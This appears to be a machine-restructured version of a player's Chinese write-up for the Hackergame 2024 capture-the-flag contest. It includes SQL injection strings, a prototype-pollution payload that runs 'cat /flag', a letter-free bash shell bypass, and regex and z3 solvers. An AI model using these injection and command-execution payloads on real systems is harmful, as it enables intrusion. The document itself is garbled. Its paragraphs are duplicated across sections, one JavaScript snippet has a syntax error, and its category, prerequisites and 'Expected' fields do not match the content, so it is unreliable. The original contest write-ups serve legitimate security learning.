# Hackergame 2024 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3F2AE2379459DBCD`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/Testla/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/Testla/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

要输入 12 条指定内容。写了 JavaScript 从 placeholder 取。做完发现原来只要改 URL 就行。

## Concept

要输入 12 条指定内容。写了 JavaScript 从 placeholder 取。做完发现原来只要改 URL 就行。

## Objective

Reproduce the documented solution for Hackergame 2024 Writeup and recover the flag.

## Prerequisites

- Install: sudo apt install pkg-config libglib2.0-dev; npm install -g snarkjs; npm install -g circomlib

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 签到
- 比大小王
- 不宽的宽字符
- PowerfulShell

## Tools

curl, python, file, docker, z3

## Phases

### analysis: 签到

要输入 12 条指定内容。写了 JavaScript 从 placeholder 取。做完发现原来只要改 URL 就行。

```javascript
document.querySelectorAll('input').forEach(e => { e.value = e.placeholder.split(/: |：/)[1]; });
// <REDACTED_FLAG>
```

### analysis: 比大小王

阅读 HTML 里的 JavaScript 代码，复制改改就行。先获取题目，再转换成答案提交。 注意立刻提交服务器会返回 检测到时空穿越，要等几秒。

```javascript
fetch(
    '/game',
    {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
        },
        body: JSON.stringify({}),
    }
)
    .then(response => response.json())
    .then(
        data => {
            setTimeout(() => {
                submit(data.values.map(x => x[0] '))
            }, 5000);
        }
    )
// <REDACTED_FLAG>
```

### analysis: 不宽的宽字符

代码读取输入字符串，转换成 std::wstring，在后面加上 you_cant_get_the_flag 之后强制转换成 char *。读 文档 可知 std::wstring 的 wchar_t 在 Windows 上是 UTF-16 编码。还提到因为 Windows 只有 16 bits 放不下 Unicode，不过最后没用上。 只要使编码后结果为 "theflag\0"，后面添加的内容就会被忽略。这里刚好 8 个字符是 2 的整数倍，如果长度不对可以在前面加 / 或者后面随便补一个字节。

```python
b'theflag\x00'.decode('utf-16le')
# '桴晥慬g'
# The flag is: <REDACTED_FLAG>. Congratulations!
```

### exploitation: PowerfulShell

能用的字符大概剩下这些： 然后一边翻 man bash 一边乱试 一开始想着找一个构造任意命令的方法，比如十进制按 ASCII 编码转成字符之类的， 但只得到了这些乱七八糟的东西。禁用了字母真的是寸步难行。 然后找到了 ${parameter:offset:length} Substring Expansion，可以用来取子串。 这个东西还支持算术运算，所以可以绕过不能用 0 的问题。 注意到我们刚好有 s 也有 h，所以只要想办法把它们拼起来就行。 感觉很碰运气，但看了官方题解这居然是预期解。

Documented artifact:
~`:{}$-_+=[]|123456789

### exploitation: PowerfulShell (command 2)

能用的字符大概剩下这些： 然后一边翻 man bash 一边乱试 一开始想着找一个构造任意命令的方法，比如十进制按 ASCII 编码转成字符之类的， 但只得到了这些乱七八糟的东西。禁用了字母真的是寸步难行。 然后找到了 ${parameter:offset:length} Substring Expansion，可以用来取子串。 这个东西还支持算术运算，所以可以绕过不能用 0 的问题。 注意到我们刚好有 s 也有 h，所以只要想办法把它们拼起来就行。 感觉很碰运气，但看了官方题解这居然是预期解。

```bash
:
~+
# /players/PowerfulShell.sh: line 16: /players: Is a directory
$1
~-
# /players/PowerfulShell.sh: line 16: ~-: command not found
$$
# /players/PowerfulShell.sh: line 16: 7: command not found
$-
# /players/PowerfulShell.sh: line 16: hB: command not found
$_
# ./PowerfulShell.sh: line 16: input: command not found
```

### exploitation: PowerfulShell (command 3)

能用的字符大概剩下这些： 然后一边翻 man bash 一边乱试 一开始想着找一个构造任意命令的方法，比如十进制按 ASCII 编码转成字符之类的， 但只得到了这些乱七八糟的东西。禁用了字母真的是寸步难行。 然后找到了 ${parameter:offset:length} Substring Expansion，可以用来取子串。 这个东西还支持算术运算，所以可以绕过不能用 0 的问题。 注意到我们刚好有 s 也有 h，所以只要想办法把它们拼起来就行。 感觉很碰运气，但看了官方题解这居然是预期解。

```bash
${-:1}
# ./PowerfulShell.sh: line 16: B: command not found
```

### analysis: Node.js is Web Scale

服务会把输入切分之后一路赋值。容易想到是 proto，乱搞一下就行。

```javascript
// set
__proto__.foo
cat /flag
// /execute?cmd=foo
// <REDACTED_FLAG>
```

### analysis: PauluGPT

/view 接口直接用输入拼接成 SQL 查询，所以可以 SQL 注入攻击。 先出了 flag2，HTML 实体要转义。再加个条件能得到 flag1。看了下原来 flag1 的消息是可见的。 打开网页的时候风扇起飞了，里面有很多换行，一做完赶紧关掉。

Documented artifact:
1' OR contents like '%<REDACTED_FLAG>
1' OR contents like '%flag%
-- <REDACTED_FLAG>
-- <REDACTED_FLAG>
1' OR contents like '%flag%' AND contents NOT LIKE '%would_xiaZHOU_hUI_guo%
-- <REDACTED_FLAG>

### analysis: 强大的正则表达式

注意到 16 能整除 10000。所以只要 x % 10000 能被 16 整除，x 也能被 16 整除。长度不超过 3 的单独处理。 flag2 花了比较多时间。 正经的做法是以当前值 mod 13 作为状态，读入新字符时左移一位原值再按位或上去更新状态。 但是没想到要怎么构造正则表达式。一度想写固定深度的 DFS 来概率题目概率过，没动手。 然后想了个歪招。按类似 flag1 的思路，当 13 的乘数里有连续的 0 时，结果会在这里分成两个 13 的倍数。比如 0b10001 * 13 == 0b11011101，可以拆分成两个 1101。数长了之后出现 000 的概率不低，如果我们将能被 13 整除的数表示成 (0|(1...))0* 的形式，多塞一点，就有一定的概率能匹配上。 结果一测连 2 20 都秒失败。因为 13 太大了，就算出现 000，如果后面是 11 或者其他很大的数，还是有很大概率会进位。 然后搜到了一篇 文章 ，想起来可以构造有限状态自动机再转换成正则表达式。Kleene's algorithm 得花时间学。JavaScript 实现 跑了半小时没跑完。找到的

```python
import itertools

'|'.join(str(i) for i in range(10))
# '0|1|2|3|4|5|6|7|8|9'

'|'.join(itertools.chain(
    (str(i * 16) for i in range(62)),
    (f'((0|1|2|3|4|5|6|7|8|9)*({"|".join(f"{i * 16:04d}" for i in range(625))}))',),
))
# <REDACTED_FLAG>
```

### analysis: 强大的正则表达式 (command 2)

注意到 16 能整除 10000。所以只要 x % 10000 能被 16 整除，x 也能被 16 整除。长度不超过 3 的单独处理。 flag2 花了比较多时间。 正经的做法是以当前值 mod 13 作为状态，读入新字符时左移一位原值再按位或上去更新状态。 但是没想到要怎么构造正则表达式。一度想写固定深度的 DFS 来概率题目概率过，没动手。 然后想了个歪招。按类似 flag1 的思路，当 13 的乘数里有连续的 0 时，结果会在这里分成两个 13 的倍数。比如 0b10001 * 13 == 0b11011101，可以拆分成两个 1101。数长了之后出现 000 的概率不低，如果我们将能被 13 整除的数表示成 (0|(1...))0* 的形式，多塞一点，就有一定的概率能匹配上。 结果一测连 2 20 都秒失败。因为 13 太大了，就算出现 000，如果后面是 11 或者其他很大的数，还是有很大概率会进位。 然后搜到了一篇 文章 ，想起来可以构造有限状态自动机再转换成正则表达式。Kleene's algorithm 得花时间学。JavaScript 实现 跑了半小时没跑完。找到的

```python
print(sum(int(len(bin(m * 13)) == len(bin(m)) + 4) for m in range(2 ** 13)) / 2 ** 13)
# 0.768310546875
```

### analysis: 惜字如金 3.0

这次每一行都会填充到 80 个字符，所以可以轻松判断哪些行缺字符。注意禁用 trim trailing whitespace。 flag1 用编辑器打开，哪里报错改哪里就行。 flag2 是 CRC 的 poly 被 XZRJ 掉了。判题程序会给出不匹配的行的 hash，所以上来就是 z3 一把梭。 3 个版本跑了好久没出解，感觉不对劲。这时突然注意到因为 crc 中的 digest 初始值固定，我们可以控制输入让它的最低位一直保持为 0，最后出一个 1，这样 crc 的结果就是 ~flip。 验证可行。但 hash 我也不知道怎么还原，还是用 z3。

```python
hash_hex = '373e653ad895'
u2, u1, u0 = 241818181881667, 279270832074457, 202208575380941
digest = (1 << 48) - 1
digest = (digest * (digest * u2 + u1) + u0) % (1 << 48)
digest == int.from_bytes(bytes.fromhex(hash_hex), "little")
# True
```

**Expected:** { printf '\xFF\xFF\xFF\xFF\xFF\xFF'; dd if=/dev/zero bs=1 count=74; echo; } > no_flip
{ printf '\xFF\xFF\xFF\xFF\xFF\xFF'; dd if=/dev/zero bs=1 count=73; printf '\x80'; echo; } > only_flip
{ cat no_flip only_flip; tail -n +3 2.py; } > get_flip.py

### analysis: 惜字如金 3.0 (command 2)

这次每一行都会填充到 80 个字符，所以可以轻松判断哪些行缺字符。注意禁用 trim trailing whitespace。 flag1 用编辑器打开，哪里报错改哪里就行。 flag2 是 CRC 的 poly 被 XZRJ 掉了。判题程序会给出不匹配的行的 hash，所以上来就是 z3 一把梭。 3 个版本跑了好久没出解，感觉不对劲。这时突然注意到因为 crc 中的 digest 初始值固定，我们可以控制输入让它的最低位一直保持为 0，最后出一个 1，这样 crc 的结果就是 ~flip。 验证可行。但 hash 我也不知道怎么还原，还是用 z3。

```python
import z3

solver = z3.Solver()
poly_degree = 48
flip = z3.BitVec("flip", poly_degree)
solver.add(flip & (1 << (poly_degree - 1)) == (1 << (poly_degree - 1)))
digest = flip ^ (1 << poly_degree) - 1
u2, u1, u0 = 241818181881667, 279270832074457, 202208575380941
digest = (digest * (digest * u2 + u1) + u0) % (1 << 48)
hash_hex = 'd77759699022'
solver.add(digest == int.from_bytes(bytes.fromhex(hash_hex), "little"))
result = solver.check()
print(result)
if result != z3.sat:
    exit(1)
m = solver.model()
print(bin(m[flip].as_long())[2:][::-1].replace('0', 'b').replace('1', 'B'))
# <REDACTED_FLAG>
```

**Expected:** { printf '\xFF\xFF\xFF\xFF\xFF\xFF'; dd if=/dev/zero bs=1 count=74; echo; } > no_flip
{ printf '\xFF\xFF\xFF\xFF\xFF\xFF'; dd if=/dev/zero bs=1 count=73; printf '\x80'; echo; } > only_flip
{ cat no_flip only_flip; tail -n +3 2.py; } > get_flip.py

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/Testla/README.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/Testla/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
